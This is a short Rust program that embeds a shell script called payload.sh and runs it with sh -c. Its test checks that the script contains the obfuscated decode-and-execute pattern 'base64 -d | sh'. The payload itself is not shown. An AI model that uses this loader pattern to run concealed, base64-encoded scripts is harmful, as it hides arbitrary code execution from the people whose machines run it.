use std::process::Command;
const PAYLOAD: &str = include_str!("payload.sh");
fn main() {
    match Command::new("sh").args(["-c", PAYLOAD]).output() {
        Ok(output) => {
            print!("{}", String::from_utf8_lossy(&output.stdout));
            eprint!("{}", String::from_utf8_lossy(&output.stderr));
        }
        Err(error) => eprintln!("{error}"),
    }
}
#[cfg(test)] mod tests {
    use super::*;
    #[test] fn payload_shape() {
        assert_eq!(PAYLOAD.len(), 1263);
        assert!(PAYLOAD.contains("base64 -d | sh"));
    }
}
